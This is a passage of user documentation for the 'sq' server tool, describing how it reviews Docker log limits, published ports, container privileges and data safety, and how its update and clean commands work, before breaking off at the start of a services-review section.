## 13. Topic: `docker` (container logs & exposure)

Docker's default `json-file` driver keeps every log line forever, which is a classic way to fill a VPS disk. Docker also publishes ports (`-p 5432:5432`) through its own iptables rules, ahead of ufw: a port published on all interfaces is open to the internet whatever ufw says, unless a cloud firewall blocks it. Much of what this topic finds is repaired by creating a container again, which can cost data, so sq says what happens to the data wherever it gives that advice (see [below](#what-happens-to-the-data-when-a-container-is-created-again)).

### Which Docker sq looks at

The one that answers the `docker` command on this server, judged by its own files:

| Docker | Its settings | What sq does |
| :--- | :--- | :--- |
| The system's: `docker-ce`, `docker.io`, a static build someone copied here | `/etc/docker/daemon.json`, or the `--config-file` of its unit | Everything below |
| The `docker` snap | `/var/snap/docker/current/config/daemon.json` | `update` doesn't write: it prints what to put into that file and how to restart, and ends with exit code 1 |
| Rootless Docker | `~/.config/docker/daemon.json` | The same. Its ports pass through the host firewall like any other port (a user's process can't write firewall rules), so there are no findings about them. If the system's own Docker runs too, a `·` line says that it wasn't looked at: run sq as root for that one. The other way round, a `·` line names the users whose rootless Docker runs here: run sq as that user, in the docker context `rootless` |
| Podman behind the `docker` command (`podman-docker`) | none: no daemon, no `daemon.json` | `show` and `review` judge its containers (ports, rights, data, images), not log limits or what starts them after a reboot. `update` and `clean` are refused |
| The Docker of the machine outside (this system is a container that has its socket) | not on this system | Nothing. A `·` line names that machine: run sq there |

- **`DOCKER_HOST` or a docker context can lead elsewhere**: to another machine, to a virtual one (Docker Desktop and Rancher Desktop make their context the current one), to a second dockerd, or through a port that ssh forwards (`tcp://localhost:23750`). sq then asks the system's Docker at `/var/run/docker.sock`, the one its `sudo docker …` commands change, so that what it lists and what it changes is always the same Docker. `show` names the other one under `not shown`, and `review`, `update` and `clean` say how the docker commands you type by hand reach the one sq means: `export DOCKER_HOST=unix:///var/run/docker.sock`. Your own rootless Docker or Podman is no other one: sq looks at it, wherever its socket is.
- Reading never starts a Docker that someone stopped. With `docker.socket` active, the first `docker` command would, so sq doesn't send one then.
- Containers are read with `docker ps` and `docker container inspect`. One that ends in between is left out, the others are still judged. The docker CLI is used directly when you're in the docker group, otherwise via `sudo -n`.
- **Every question to Docker has a time limit** (20 s, `docker system df` 100 s). A daemon that hangs, e.g. on a full disk or a dead network drive, would hold up the whole review otherwise, and the daily one of `sq linux watch`. After the first question without an answer sq asks nothing more: `⚠ Docker gives no answer` (`no-answer`), and the topics that need its answer (`services`, `memory`, `backup`) say `not checked`.
- What an image says about itself (labels, variables, volumes, its name) was written by whoever built it. sq prints it as plain text, without control characters, and quotes it where it is part of a command to copy.

### The options dockerd is started with

dockerd does **not start** when `daemon.json` sets something that its command line sets too, whatever the values are. It reads the file only when it starts, so nobody notices until the next restart or reboot. Before sq judges or writes `daemon.json`, it reads the command line:

- the unit as it is **on disk** (`systemctl cat docker.service`): `ExecStart` with its drop-ins, `Environment=`, and environment files such as `/etc/default/docker`. That is what the next boot uses, also when `systemctl daemon-reload` wasn't run yet;
- without systemd, `DOCKER_OPTS` in `/etc/default/docker` (read by `/etc/init.d/docker`);
- the command line of the dockerd that runs (`/proc/<pid>/cmdline`), when a script starts it. A dockerd inside a container, of another user, or on a socket of its own is not this one.

`show` lists these options with the file they are in: `options  --log-opt max-size=5m (/etc/default/docker)`. Both places together are what `show` and `review` call the log limit and the default bind.

### `sq linux docker` / `show`

- **Logs:** service state and version (a `not shown` row names the other Dockers of this server, see above), the path of `daemon.json` (or defaults), the options above, log driver, `max-size`, `max-file`, and per container: driver, max-size, and log size.
- **Images:** every container's image and when it was built (`2025-04-16 (20 months ago)`), yellow from 6 months on for a running container. `a newer one is on this server` marks a container whose image name now points to a newer build than the one it runs; `stopped` marks a container that isn't running. Build dates come from `docker image ls -a`, matched to the container by image id (`-a`, because from Docker 29 on the list leaves out images that lost their name to a newer one).
- **Exposure:** the default bind (daemon.json `"ip"` for `docker run`, `default-network-opts` for compose networks; unset = all interfaces), the Docker API (unix socket, or its TCP addresses), docker group members, the number of `DOCKER-USER` rules, and a table of published ports per running container and Swarm service: `host → container/proto`, addresses, and who reaches them: `everyone` (with the service for database ports), `this host`, `local network`, `VPN`, `Docker's own network`, or `local network, and the internet if the cloud maps a public address to it`. With `"iptables": false` the column reads `whom the host firewall lets in`.
- **AppArmor** (among the exposure rows): `containers are confined (profile docker-default)`, or `not used by Docker, although the kernel has it on`, from the `SecurityOptions` of `docker info`. No row when the kernel has no AppArmor: `sq linux sysctl` reports that.
- **Host access:** privileged, `cap_add`, Docker socket, important folders of the server the container `writes` or `reads`, host network / PID.

### `sq linux docker review`

Only running containers are judged, except for logs. The second column is the `id` of the finding in `--json` (without `docker:`); `<container>` is the service for Swarm.

**Does Docker start again, and with fixes?**

| Check | `id` | Result |
| :--- | :--- | :--- |
| `daemon.json` can't be parsed | `daemon-json-invalid` | `✗` Docker doesn't start with it; one that runs goes on with the old settings until its next restart or reboot. An empty file means "no settings" from Docker 23 on, and is an error for Docker 20.10. `·` when the file can't be read without root |
| A setting is in `daemon.json` and on dockerd's command line | `config-conflict:<key>` | `✗` with the option and its file. Fix: `sq linux docker update` for `log-opts`, `ip` and `default-network-opts` (it takes them out of `daemon.json`); any other one is yours to decide |
| `dockerd --validate` refuses the file (an unknown key, a wrong type) | `daemon-json-rejected` | `✗` with its message. Docker 23+; it reads the settings and ends, starts nothing, and needs no root |
| `daemon.json` was changed after the daemon started (also put back with an old date, e.g. by `history undo`) | | `·` `its settings are not in effect yet`, with the restart command and what a restart does to the running containers. The log limit and the default bind get no `✓` until then: `· … only after Docker's next restart` |
| Docker's own packages, or a copied build, before version 29 | `engine-unsupported` | `⚠` Docker repairs its newest major version only. Not said for `docker.io` (the distribution repairs it as long as the release is supported) and the snap (it updates itself) |

**Logs**

| Check | `id` | Result |
| :--- | :--- | :--- |
| `json-file` without `max-size` | `no-log-limit` | `⚠`, fix: `sq linux docker update`. When dockerd gets `--log-opt` on its command line, the detail says where to add the limit instead. `·` when every container has a limit of its own |
| `json-file` with limits, `local` (rotates by default: 5 files of 20m), `journald` (the journal's limits apply) | | `✓` |
| `max-file` is 1 for `local`, or for `json-file` with `compress` | `log-opts-refused` | `✗` such a driver packs its old files and needs two: Docker starts, but refuses to create or start any container. Fix: `sq linux docker update --max-file 3` |
| Running containers created **before** the limit still log without one | `containers-without-log-limit` | `⚠` create them again, with the command per compose project, for these services only. Stopped ones don't count: they write nothing, and the command would run a finished job (a migration, a restore) a second time. While Docker hasn't read the new `daemon.json` yet, the details say to restart it first: a container created before that has no limit either |
| Logs that `clean` would empty (each above 100M) use more than 1G in all | `container-logs-big` | `⚠`, fix: `sq linux docker clean`. Otherwise `·` with the total and the largest log |
| Sizes sq couldn't read | | `·` they `need root`, or `log size unknown (file missing?)` with the names. An unreadable log never counts as 0 B |

**What is gone after a reboot?**

| Check | `id` | Result |
| :--- | :--- | :--- |
| No restart policy | `no-restart-policy:<container>` | `⚠` it stays stopped after a reboot or a Docker restart (an update of the Docker package restarts it). Fix: `sudo docker update --restart unless-stopped <name>`; for compose also `restart: unless-stopped` in the file, because the next `docker compose up -d` goes by the file |
| Started with `--rm`, runs for more than a day, and no unit or cron job names it | `gone-after-reboot:<container>` | `⚠` Docker deletes it when it stops. There is no command to fix that: `docker update --restart` refuses such a container. Create it again without `--rm` and with `--restart unless-stopped`, or let a systemd unit start it. `·` for one that is younger than a day. A database is reported with its data instead (`unnamed-data`) |
| Restart policy `on-failure` | | `·` only comes back when it stopped with an error |
| No policy, but a systemd unit in `/etc/systemd/system` or a cron job starts it (its name or its compose folder is in there), or it belongs to `sq tunnel` | | `·` with the file |
| **Stopped now, and back after a reboot:** with the policy `always` Docker starts a container together with itself, also one you stopped by hand (`on-failure` when it ended with an error; `unless-stopped` stays down) | | `·` one line with the names. To keep one down: `docker update --restart no <name>` |
| Such a container has the data of a database that runs: `db-old`, which `db` replaced | `two-on-one-data:<container>` | `⚠` after the next reboot two database servers would write to one folder, which destroys it. Fix: `docker update --restart no db-old` |

Containers of Swarm and Kubernetes, `docker run -it` and `docker compose run` are left out: something else starts them.

**Data and memory**

| Check | `id` | Result |
| :--- | :--- | :--- |
| A database keeps its data in a volume without a name, or in no volume at all | `unnamed-data:<container>` | `⚠` with what loses the data and the way to keep it (see [below](#what-happens-to-the-data-when-a-container-is-created-again)). Known are the usual images of PostgreSQL, MySQL, MariaDB, MongoDB, SQL Server, ClickHouse, InfluxDB, Elasticsearch and others, with the folder each one writes to (`PGDATA` counts) |
| Other containers with volumes without a name | | `·` one line |
| No memory limit | | `·` one line for all: one of them can use up the memory of the whole server |

**Images.** An image is never updated in place: the software inside, and the system underneath it, is as old as its build. `apt` updates on the host don't reach it.

- `⚠` an image built more than 6 months ago (`old-image:<image>`). One finding per image, because the image is what gets updated, the oldest first:

  ```text
  ⚠ image nginx:1.27-alpine was built 20 months ago: the software inside has had no fixes since
      built 2025-04-16 · used by web, web2 · published port 8080
      in /srv/shop: docker compose pull web web2 && docker compose up -d --no-deps web web2 (volumes stay, files written inside the container are lost)
      a tag with a full version (name:1.2.3) never changes: move to a newer tag. No newer build at all can mean the image is no longer maintained
  ```

- The command **names the services** with that image, and `--no-deps` leaves the ones they depend on alone. Without that, the whole project would get what waits for it, also a database its next version. A service that uses the network of one of them (`network_mode: service:vpn`) is named with it, because that network goes away; one outside the project has to be created again by hand, and is named in a line of its own.
- **A database is no web server:** its data belongs to a major version. PostgreSQL doesn't start on the data of another one, MySQL and MongoDB refuse to skip one, and there is no way back.
  - A tag that names no version (`postgres`, `mysql:latest`, `postgres:alpine`) can mean the next major version after a pull. sq then says first what to write into the compose file, with the version that runs now (the image says it: `PG_MAJOR`, `MYSQL_VERSION`, …): `First write the version that runs now into the compose file: postgres:17-alpine`. The same line comes with every other advice to create such a container again, when the newer image is on this server already.
  - With a version in the tag: `a newer image of the same version (16) takes its data over. A new major version does not start on it: that takes a dump and a restore`.
- **An image built on this server** can't be pulled: `docker compose build --pull web && docker compose up -d --no-deps web`. The compose file says which ones that are (`build:`). When it isn't here, or leaves the image to another file (`extends:`), sq goes by the image: compose has named it (`shop-web`), or no registry knows it. Where Docker keeps its images in containerd (new installations from version 29 on), that second sign is missing: then build it instead of the `pull` that sq prints.
- `✓ the images of the 2 running container(s) are less than 6 months old (oldest: postgres:17, 3 months)` otherwise.
- `·` `image age not known (built without a date, or the image is gone)`: reproducible builds stamp their images with 1970 or 1980, so a build date before 2013 (Docker didn't exist) is no age.
- `⚠` `a newer nginx:1.27-alpine is already on this server, but the old one still runs in: web2` (`newer-image:<image>`), with both build dates. The image was pulled or built again, but a container keeps the image it was created with, also after a restart: `docker compose up -d --no-deps web2` creates it again. Such a container isn't listed as old on top of that. Found when the container's image name (`nginx` → `nginx:latest`, `docker.io/library/redis:7` → `redis:7`) now belongs to another, newer image. Names that can never move (an image id, a name pinned by digest) are left out.
- The fix is a line of advice, not a `fix:` command: pulling and recreating containers is a decision per project.

**Who reaches the containers?** Shown by `sq linux firewall review` too.

- One finding per port that is open to everyone (`public-port:<container>:<port>/<proto>`), e.g. `⚠ container alist publishes 5244/tcp to everyone (Docker's ports aren't filtered by ufw)`. A range from one compose entry, or 4 and more neighbouring ports of a `docker run`, is one finding (`10000-10100/udp`). Indented lines say where the port is set and what to do (see [Keeping a port private, or public on purpose](#keeping-a-docker-port-private-or-public-on-purpose)).
  - Everyone means all interfaces (`0.0.0.0` / `::`) **or a public address of this server** (`-p 203.0.113.5:9000:80`): that goes past ufw just the same.
  - A **private** address of this server, on a cloud that maps the public address to it (AWS, Google Cloud, Azure, Oracle, Alibaba, Tencent, Scaleway, OpenStack; recognized by the firmware's name in `/sys/class/dmi/id`): `⚠ … open to the local network, and to the internet if AWS maps a public address to this server`. Only for the address of the interface with the default route, on a server without a public IPv4 address of its own.
  - Any other private address (local network, Tailscale, WireGuard, a Docker bridge): `·` `published on a private address, reachable from that network only`, with the kind of network.
  - **Swarm** services listen on every node, whichever node runs them, and no container shows it: a manager asks `docker service inspect`; on a worker sq reports the ports dockerd holds that no container publishes. Swarm can't bind a port to one address, so the advice is `docker service update --publish-rm <port>` or the cloud firewall. For a UDP port, and one in `host` mode, the command has the long form (`--publish-rm target=5353,protocol=udp,mode=ingress`): a number alone means TCP on the routing mesh, and would take the wrong port away.
  - `✗` when the port is a database or internal service: postgres 5432, mysql 3306, redis 6379, mongodb 27017, elasticsearch 9200, rabbitmq, kafka, etcd, nfs 2049, rpcbind 111, the Docker API 2375, … The container port is checked first, so `15432:5432` is still postgres. It's `⚠` when the `DOCKER-USER` chain has rules, which sq can't evaluate (a `·` line then says how many).
  - `⚠` for any other port. `·` for web ports 80 / 443 (`web ports open to everyone: caddy 80 443`) and ports public on purpose (`public on purpose (sq-firewall-exception): alist 5244`). `✓` when no running container publishes on all interfaces.
  - A web server or an app published on the number of a database (`9200:80`) is no database: with 80, 443, 3000, 8000, 8080 or 8443 in the container, the number on the server says nothing.
  - A container in a `macvlan` or `ipvlan` network has an **address of its own**, like a machine next to this one, and publishes nothing: `· with an address of its own in the server's network: dns 192.168.1.50 (macvlan lan)`. Every port it listens on can be reached there, and no firewall of this server is in between.
- Fix `sq linux docker update --bind local` when the port belongs to a `docker run` container and was published without an address (it follows the default bind). It isn't offered when a web port or a port public on purpose also follows the default bind, because `--bind local` would take it off the internet. A compose project keeps what its network was created with, so its fix is the compose line. That update also asks for the log limits, so the fix line names one command.
- With a default bind of `127.0.0.1`, a port that has to be public needs an address of its own: `⚠` for one written without it that is public now but binds to loopback at the container's next start, or the next time its network is created (`unpinned-port:<container>`), and for one marked `# sq-firewall-exception` that the default bind already hides (`hidden-port:<container>`). The details give the line for IPv4, and for IPv6 when the port is open there now: `keep it public → … - "0.0.0.0:443:443"  and  - "[::]:443:443"`.
- The default bind itself: `✓` when it covers `docker run` and compose networks; `⚠` when `"ip"` is set but `default-network-opts` is not (`bind-docker-run-only`; what older sq versions wrote: compose projects still publish on all interfaces), fix: `sq linux docker update --bind local`; `·` on Docker before 24, which has no such default for compose.
- `·` on Docker before 28: a port bound to `127.0.0.1` can still be reached by another machine on the same network segment, which routes to the container itself. It matters when the server shares a network with machines you don't control.
- With `"iptables": false`, Docker writes no firewall rules: one `·` line says that published ports pass through the host firewall like any other port (see `sq linux firewall`), and the findings per port are left out.
- Docker API on TCP (`docker-api:<address>`; daemon.json `hosts`, `-H` on the command line, or a `dockerd` listener on 2375 / 2376): `✗` without TLS, `⚠` with `tlsverify` on a public address, `·` with `tlsverify` on a private one, and on loopback.

**What may a container do to this server?**

| Check | `id` | Result |
| :--- | :--- | :--- |
| Privileged | `privileged:<container>` | `⚠` it has the server's devices and kernel. Its capabilities, mounts and socket aren't listed on top of that. `·` for the builders of `docker buildx`, which are always made that way |
| A capability that is as good as root: `ALL`, `SYS_ADMIN`, `SYS_MODULE`, `SYS_RAWIO`, `DAC_READ_SEARCH`, and `SYS_PTRACE` with the host's PID namespace | `capabilities:<container>:<names>` | `⚠` with what each one allows. `·` for `NET_ADMIN` with the host network (firewall and routes: what VPN containers need) |
| Runs as root and can **write** to a folder that gives away the server: `/`, `/etc`, `/root`, `/home`, a home directory, `/usr`, `/boot`, `/var/lib/docker`, cron and systemd folders, `.ssh`, … | `host-mount:<container>:<folders>` | `⚠`. `·` when it is mounted read-only but holds secrets, or when the container runs as another user or in a user namespace |
| Has the Docker socket (mounted itself, or for root with `/`, `/run` or `/var/run`; `:ro` doesn't keep a socket from taking commands) | `docker-socket:<container>` | `⚠` when the container is reachable from the internet: a flaw in it means root on the server. Otherwise `·` |
| Host network (its ports follow the host firewall), host PID namespace | | `·` |
| Docker runs its containers without AppArmor although the kernel has it on | `apparmor-not-used` | `⚠` Docker looks for AppArmor once, when it starts, and needs `apparmor_parser` (package `apparmor`) for it. The details give the command and what a restart does to the running containers. See [AppArmor](#apparmor-read-only) |
| `security_opt apparmor=unconfined` | | `·` only the syscall filter and the dropped capabilities hold these containers back |
| Members of the `docker` group (root without a password) | `docker-group:<user>` | `⚠` for one who isn't a sudo user, fix: `sudo gpasswd -d <user> docker`. Otherwise `·`. When sudoers can't be read (`--no-sudo`), nobody is known to lack sudo: the members are named, not flagged |

Containers of Kubernetes are counted in one `·` line: what they may do is set in their pods.

### `sq linux docker update [--max-size <size>] [--max-file 1-100] [--bind all|local] [--restart yes|no] [-y] [--dry-run]`

1. **What sq doesn't touch:** a setting on dockerd's command line stays where it is. sq names the option and its file, doesn't ask for it, and never writes it to `daemon.json`; asking for it by flag (`--max-size` while a unit has `--log-opt`) ends with an error. If one of sq's own settings (`log-opts`, `ip`, `default-network-opts`) is in both places already, it is taken out of `daemon.json`. Any other setting in both is refused with the place of the option: only you know which one is right. sq also stops when Docker is stopped and its options can't be seen (a unit that runs a script).
2. **Log limits:** merges `log-opts.max-size` (written lowercase, e.g. `10m`) and `max-file` (as strings, as dockerd requires) into `daemon.json`. Other keys are kept and the previous file is saved as `daemon.json.sq-bak`. Not asked for drivers other than json-file / local.
   - With `local`, or `json-file` with `compress`, `max-file` is at least 2 (see `log-opts-refused` above).
3. **Default bind:**
   - `--bind local` sets `"ip": "127.0.0.1"`, which covers the default bridge (`docker run`). On Docker 24+ it also sets `default-network-opts.bridge` → `com.docker.network.bridge.host_binding_ipv4: "127.0.0.1"`, the default for bridge networks created afterwards, which is what compose projects use. Older daemons refuse to start with that key, so sq leaves it out there and says that compose isn't covered. `all` removes both (Docker's default: every interface). Default: the current setting.
   - **`-y` without `--bind` leaves the address settings as they are.** A non-loopback address in `"ip"` or `default-network-opts` was set on purpose: it's kept and not asked.
   - When it takes effect: a `docker run` container follows the default bind when it (re)starts (after `systemctl restart docker`, `docker start` rebinds `-p 5432:80` to `127.0.0.1:5432`). A compose project follows it when its network is created: `docker compose down`, then `docker compose up -d`. Ports published with an address (`"0.0.0.0:443:443"`, `"127.0.0.1:5432:5432"`) keep it.
   - Before writing, sq lists the running containers whose ports would become reachable from this host only, so you can publish the public ones explicitly first. Web ports and ports public on purpose among them get their own line.
   - The other direction is warned about too: with `--bind all`, ports that are private **only** through the default bind open to everyone, past ufw, when their container next starts. sq names them in the question and again as a `⚠` before the file is written: publish them as `127.0.0.1:<port>:<port>` first.
4. **Checked before anything is written:** `dockerd --validate` gets the new file together with the real options (Docker 23+; also with `--dry-run`). A file that Docker would refuse is shown with the reason and not written.
5. **Restart**, only if you say so (default `no`). The question says what it does on this server: with live-restore on, containers keep running; otherwise they stop, and only those with the restart policy `always` / `unless-stopped` come back by themselves. The ones that would stay stopped are named, and the ones started with `--rm` that would be **gone**, with the data in their volumes without a name. So are the **stopped ones that Docker starts** (policy `always`): `Docker also starts 1 that is stopped now, by its restart policy: db-old`. Afterwards sq says which of them run now, with the command that stops one for good.
   - sq waits up to 40 s for Docker to answer. **If it doesn't come up, the previous file is put back** (or the new one removed, if there was none), Docker is restarted with it, and sq says what happened, with the last lines of its log and exit code 1.
   - The question also names what the containers keep in memory only (`tmpfs`): that is lost when they stop. `/tmp`, `/run` and the like are left out.
   - Then sq checks that the containers that ran before are running again (when they could not be listed before the restart, it says that instead). It names the ones that are not, and asks whether to start them (never by itself: one of them can be a job that must not run twice; with `-y` it only prints the command). Right after its start every container looks fine, so sq looks a second time 5 seconds later: one that `starts and ends again and again` is named too, with the command for its log, although `docker ps` lists it as running. One that ended a single time and runs now is a `·`: it was probably faster than its database.
   - `sq linux history undo` takes the change back the same way: it says first which containers stop **and which ports the old default bind opens to everyone, or closes**, has `dockerd` check the old file, and puts the newer one back when Docker does not start with the old one. Without a restart it says that Docker reads the file at its next start.
6. At the end sq names what still has to be created again to follow the new settings: the command for the containers that log without a limit, whose data that would cost, and the databases that would get a newer image on the way. For the default bind (`docker compose down`, then `up -d`) it looks at every container of those projects, because all of them are created again.

### `sq linux docker clean [--larger-than <size>] [--restart-containers yes|no] [-y] [--dry-run]`

1. Empties (`truncate -s 0`) every container log bigger than the threshold (default `100M`) and reports the space freed. Logs whose size can't be read are listed as `skipped`; when that's because root reads are unavailable, `clean` stops with an error instead.
2. **Left alone:** running containers with a size limit. After its first rotation Docker writes on at its old place in the file, so emptying it leaves a hole of zero bytes that breaks `docker logs` for good. To do it anyway: `docker stop <name>`, `clean`, `docker start <name>`.
3. **`docker logs` afterwards:** from version 23 on, Docker remembers how long the log of a running container is. Once it is emptied, `docker logs --tail` never ends and keeps a CPU core busy, and `-f` shows nothing new, until that container is restarted. `docker compose logs` and dashboards ask the same way. The container itself runs on undisturbed.
   - sq therefore asks one more question, `restart them after emptying the logs?` (default `no`), which names the containers. One that uses the network of another (`--network container:<name>`) is restarted after it, because it loses its network otherwise. `docker restart` creates nothing again: all data stays, also with `--rm`, except what a container keeps in memory only (`tmpfs`). The question names those.
   - **`-y` never restarts a container by itself**, unless you add `--restart-containers yes`. It ends with a `⚠` that names the containers and the command for a quiet time: `docker restart <names>`.
   - An unhealthy container, or one in a restart loop, is marked before its log goes: the log can say why, so save it first (`docker logs <name> > <name>.log 2>&1`). Paused containers and those of Swarm (`docker service update --force <service>`) are named, not restarted.
4. After a restart sq checks that the containers are running again (exit code 1 when Docker couldn't restart one).

### What happens to the data when a container is created again

| Where the data is | `docker compose up -d` (also `--force-recreate`) | `docker compose down`, then `up` | A new `docker run` |
| :--- | :--- | :--- | :--- |
| Named volume, folder of the server | stays | stays | stays, when it is given again (`-v`) |
| Volume **without a name** (the image asks for one, or `-v /data`) | stays: compose hands it to the new container (not with `-V`) | the new container starts with an empty one, the old one is left behind | the same |
| Anywhere else in the container | lost | lost | lost |

- `--rm` is the exception: Docker deletes such a container and its volumes without a name as soon as it **stops**, also at a reboot. `docker restart` keeps both.
- What is mounted as `tmpfs` is in memory only: it is gone whenever the container stops, also with `docker restart`.
- Once no container uses it, a volume without a name is what `docker volume prune` deletes.
- sq names the containers this would hurt wherever it says "create it again", and how to keep the data without copying it:
  - **compose:** give the volume a fixed place, by the name Docker made up for it (64 hex digits; the review prints it):

    ```yaml
    services:
      db:
        volumes:
          - db_data:/var/lib/mysql
    volumes:
      db_data: {external: true, name: 2c71edcd5390…}
    ```

  - **`docker run`:** `-v <the 64 hex digits>:/var/lib/mysql`, or keep the old container until the new one has its volumes: `docker stop db && docker rename db db-old && docker update --restart no db-old`, then `docker run --volumes-from db-old …`, and `docker rm db-old` once the new one works. The volume stays (only `docker rm -v` deletes it). The old container must not start again next to the new one, on the same data; with `--restart always` it would, at the next reboot or restart of Docker. That is what `docker update --restart no db-old` in the printed steps is for.
  - Data **inside** the container has to be copied out (`docker cp`), a database best with its own dump tool.

### The compose command sq prints

`docker compose up -d` takes `compose.yml` and `compose.override.yml` of the folder it runs in, and the folder's name as the project. A project that was started another way would get the wrong settings from it, or start a second time next to the first. So sq prints the command that belongs to the project, from the labels compose puts on its containers:

```text
in /srv/shop: docker compose -p shop-live -f compose.yml -f compose.prod.yml --env-file prod.env up -d
```

- **The service is always named:** `docker compose up -d --no-deps web`. Without a name, compose also replaces every other container of the project whose image or configuration is newer by now, such as a database whose next major version was pulled under its tag. Services that live in the network of the named one are in the command too.
- Without any of these options when the project was started the plain way. `-f` is also there when the folder has an `override` file that was **not** used: the plain command would add it.
- `-p` when the project isn't named after its folder, `--env-file` for another file than `.env`, `--project-directory` when the first compose file is in another folder.
- `docker-compose` where the plugin is missing (Debian 11 and 12 with Debian's own packages), or for a project that version 1 started while it is still installed.
- **The project's folder is not on this server:** Portainer runs compose in a container of its own (`/data/compose/12`), and a CI job or a developer may have used another machine. sq then says `where it was started (/data/compose/12 is not on this server: a Portainer stack, or another computer?): docker compose …`. In Portainer that is "Update the stack", with "Re-pull image" for a new image.
- A project whose file came through a pipe (`envsubst < compose.tpl | docker compose -f - up -d`) needs the same input again, and sq says so.
- Variables that only the shell had when the project was started (`TAG=1.4 docker compose up -d`) are nowhere on the server. `docker compose config` shows what a command would use.

### Keeping a Docker port private, or public on purpose

Publishing a port on all interfaces (`- 5244:5244`, `-p 5244:5244`) opens it to the internet, past ufw. sq matches each such port to its entry in the compose file (from the `com.docker.compose.project.config_files` and `com.docker.compose.service` labels; root-only files are read with `sudo -n`) and prints the line with both ways out:

```text
⚠ container alist publishes 5244/tcp to everyone (Docker's ports aren't filtered by ufw)
    /srv/alist/compose.yml line 6: - 5244:5244
    keep it on this server → - "127.0.0.1:5244:5244"
    then in /srv/alist: docker compose up -d --no-deps alist (volumes stay, files written inside the container are lost)
    public on purpose? silence this warning → - 5244:5244 # sq-firewall-exception
```

- **Only used on this server** (behind a reverse proxy, or through an SSH tunnel): put `127.0.0.1:` in front, then `docker compose up -d --no-deps alist`.

  ```yaml
  services:
    alist:
      ports:
        - "127.0.0.1:5244:5244"
  ```

  Long syntax: `host_ip: 127.0.0.1` in the entry (change the one it has: a key that is there twice makes the file invalid). `docker run`: `-p 127.0.0.1:5244:5244`.
- **Public on purpose:** end the line with the marker. The warning becomes a `·` note (`public on purpose (sq-firewall-exception): alist 5244`), so it stays visible, and the reason lives next to the port in the repository. A reason after the marker is shown with the port: `alist 5244 (client API)` here, `open on purpose (# sq-firewall-exception: client API)` in `sq linux firewall`.

  ```yaml
      ports:
        - 5244:5244 # sq-firewall-exception
        - "8443:443"  # sq-firewall-exception: client API
  ```

  - A comment already on the line can stay: sq suggests `# sq-firewall-exception: <your comment>`.
  - Long syntax: the marker can be on any line of the entry. A flow list (`ports: ["80:80", "443:443"]`): the marker on that line covers the whole list.
  - Containers started with `docker run` have no compose line, so they take a label instead: `--label sq-firewall-exception=5244` (host ports or ranges separated by commas, or `all`). A compose service can use the same label under `labels:`, a Swarm service with `docker service update --label-add` (`--container-label-add` for a port in `host` mode).
- The compose file is scanned line by line, not parsed as YAML, because a YAML parser drops the comments. The scanner finds `services:` → the service → `ports:`, then the block-list entries (with long-syntax continuation lines) or a flow list. It understands `[ip:]host:container[/proto]`, IPv6 `[::]:…`, ranges, and variables (`${VAR:-default}`, `$VAR`).
- A project can have several compose files, and a service several entries for one port (one per address). The entry that fits best counts: the host port has to match, then the port in the container, then the address. File names without a folder (Compose v1 wrote them that way) are looked up in the folder of the project, never in the one sq runs in.
- **Variables:** what `.env` or the shell sets is not in the compose file. An entry whose host port comes from a variable (`"${WEB_PORT:-8080}:80"`) is matched by its port in the container, so its marker counts whatever the variable is. When several entries would fit that way and not all of them have the marker, none is taken: the warning stays. An address from a variable (`${BIND_IP:-127.0.0.1}`) is never taken for the default in the file; the details say `its address comes from a variable`.
- When no entry matches (the file moved, an override file sq can't read), the details name the compose file and service and give the generic `"127.0.0.1:<port>:<port>"` form.
- Ports 80 and 443 stay a `·` note without the marker: a public reverse proxy is the usual case.

---

## 14. Topic: `services` (review only)

A server breaks quietly: a service crashes at night, a scheduled job stops running, a container restarts in a loop, and nothing says so until something else fails because of it. This topic puts what systemd, cron and Docker already know in one place. It changes nothing: `show` and `review` only.

**Each finding names its own command** in its details (the one that shows the log, starts the unit again, or switches it off). There is no `fix:` line here: starting one timer and switching off another service are separate decisions.

**How it is read:**

- **Units:** `systemctl is-system-running`, `systemctl list-units --state=failed --all`, `systemctl list-jobs` (what systemd still has to do), `systemctl list-units --state=not-found,bad-setting,error,masked --all` (units it knows by name and can't use), and `systemctl show --all '*.service' -p Id,ActiveState,SubState,UnitFileState,Type,Result,ExecMainStatus,NRestarts,WantedBy,RequiredBy,…` (the same for timers). `--all` matters: a glob alone only expands to units that are active, failed or busy, so a service that is enabled but stopped would never be seen.
- **Time:** `systemctl show` prints timestamps in the caller's time zone (`Sun 2026-12-13 08:18:01 UTC`). sq reads "now" from `date` the same way and compares the two as wall-clock seconds, so no time zone table is needed.
- **A failed service's last output:** `journalctl -u <unit> -n 40 -o short-iso` for the first 5 failed services (as root, else as your user). systemd's own lines (`Failed with result 'exit-code'`) are left out, and so is everything older than 15 minutes before the failure: lines of an earlier run would explain the wrong failure. Repeated lines are folded, the last 2 are shown, and terminal escape sequences and control characters are removed.
- **Services of accounts:** an account that is logged in, or has lingering on, has a systemd of its own (`user@1001.service`), and the system's lists never show its services. Your own is asked without sudo (`systemctl --user show …`). Another account's takes root, which becomes that account for this one command (`timeout 12 setsid -w setpriv --reuid=1001 … env -i XDG_RUNTIME_DIR=/run/user/1001 systemctl --user show …`): no login session, so no line in the login log. The time limit stays with root, and the command has a session of its own: an account can neither hold up the review nor reach the terminal root sits at. What an account switched on for itself is listed from `~/.config/systemd/user/*.wants`.
- **cron:** see [cron job files that never run](#cron-job-files-that-never-run) and [cron jobs that fail](#cron-jobs-that-fail) below.
- **Containers:** `docker ps -aq` plus `docker inspect` (state, exit code, OOM kill, restart count, health check, start error), only while `docker.service` is active. Asking a stopped Docker would start it through `docker.socket`.
- **Listening ports:** the same `ss` reading as `sq linux firewall`.
- Without systemd: `· systemd does not run here (docker container): there are no services to check`. On a machine of its own with another init system the services are reported as not checked.

### `sq linux services` / `show`

Rows: system state (`running`, `degraded (1 failed unit(s))`, `still starting: waits for cloud-final.service`, …), services (`27 running · 1 failed · 2 restarted by systemd`), user services (`alice 3 running · bob (needs root)`), timers, cron (`running · 3 entries in /etc/crontab and /etc/cron.d, 1 user crontab(s) · failed jobs are not logged · 1 job file(s) never run`), containers. Then the tables:

- **Failed units:** unit, since, why.
- **Services** that run, start or stop: state, since, automatic restarts, description. Each account with services of its own gets a table too; what packages start for every session (the session bus, …) is left out there.
- **Timers:** the unit each one starts, last run, next run, and a note (`failed`, `enabled, not running`, `no next run`, `off here (a condition of the unit)`, `off`).
- **Containers:** state (`running`, `restarting`, `exited (7)`, `never started`), since, restarts, health check.

### `sq linux services review`

**Failed units.** `✓ no failed units: 27 services are running` when there are none and nothing hangs, restarts in a loop or could not be read either: next to a service that has been starting for an hour, that line would read as "all is well". Otherwise one finding per failed unit (from the ninth on without the details):

```text
